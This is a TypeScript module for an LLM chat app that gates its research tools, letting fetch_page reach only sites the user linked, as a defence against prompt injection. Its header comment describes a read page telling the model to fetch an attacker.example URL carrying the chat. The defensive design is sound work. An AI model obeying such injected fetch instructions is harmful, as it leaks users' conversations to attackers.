import type { Message } from '../src/types.ts'
import { RESEARCH_PLUGIN } from './memory.ts'

/**
 * Which research tools a turn may use (OWASP LLM02/LLM06).
 *
 * Every deep-research tool but one talks only to fixed services: Brave or
 * Tavily, and Wikipedia. fetch_page goes wherever the model says, so a page
 * the model read could tell it to "fetch" https://attacker.example/?d=<the
 * chat>. So fetch_page is offered only when you wrote a link in this chat,
 * and lm-chat runs it itself (a call the model wrote as text) only for a page
 * on a site you linked to.
 */

/** deep-research's tools that reach only fixed services. A tool it adds later is left out until listed here. */
export const RESEARCH_TOOLS = ['research', 'web_search', 'wikipedia_search', 'current_datetime']
export const FETCH_TOOL = 'fetch_page'

export interface Integration {
  type: 'plugin'
  id: string
  allowed_tools?: string[]
}

/**
 * The links in some text, as https:// URLs, without the punctuation a
 * sentence puts after them. A link written without a scheme counts too
 * ("www.example.com", "example.com/cv"), as people write them.
 */
export function linksIn(text: string): string[] {
  const found: string[] = []
  const pattern = /\bhttps?:\/\/[^\s<>"'`]+|(?<![@\w.-])(?:[a-z0-9](?:[a-z0-9-]*[a-z0-9])?\.)+[a-z]{2,}(?:\/[^\s<>"'`]*)?/gi
  for (const m of text.matchAll(pattern)) {
    const link = m[0].replace(/[.,;:!?)\]}]+$/, '')
    found.push(/^https?:\/\//i.test(link) ? link : `https://${link}`)
  }
  return found
}

/** A site, as compared for fetch_page: its host, lowercased, with no leading "www.". */
export function siteOf(url: string): string | null {
  try {
    return new URL(url).hostname.toLowerCase().replace(/^www\./, '')
  } catch {
    return null
  }
}

/** The links you wrote in this chat: in this message and your earlier ones. */
export function yourLinks(text: string, history: Message[]): string[] {
  return [...new Set([...history.filter((m) => m.role === 'user').flatMap((m) => linksIn(m.text ?? '')), ...linksIn(text)])]
}

/** deep-research as this turn offers it: fetch_page only when you've written a link. */
export function researchIntegration(links: string[]): Integration {
  return { type: 'plugin', id: RESEARCH_PLUGIN, allowed_tools: links.length ? [...RESEARCH_TOOLS, FETCH_TOOL] : [...RESEARCH_TOOLS] }
}

/**
 * The plugins that may run `call` this turn, or why none may: a plugin
 * offered with an allowed_tools list runs only those, and fetch_page runs
 * only on a link you wrote.
 */
export function pluginsFor(
  call: { name: string; args: Record<string, unknown> },
  integrations: Integration[],
  links: string[],
): { plugins: string[] } | { refused: string } {
  const plugins = integrations.filter((i) => !i.allowed_tools || i.allowed_tools.includes(call.name)).map((i) => i.id)
  if (!plugins.length) return { refused: `${call.name} isn't offered in this chat.` }
  if (call.name === FETCH_TOOL) {
    // Any page of a site you named: data sent there goes to a site you chose, not an attacker's.
    const url = typeof call.args.url === 'string' ? call.args.url.trim() : ''
    const site = siteOf(url)
    if (!site || !links.some((l) => siteOf(l) === site)) {
      return { refused: `lm-chat reads only sites you linked to in this chat, and ${url || 'that'} isn't on one of them.` }
    }
  }
  return { plugins }
}
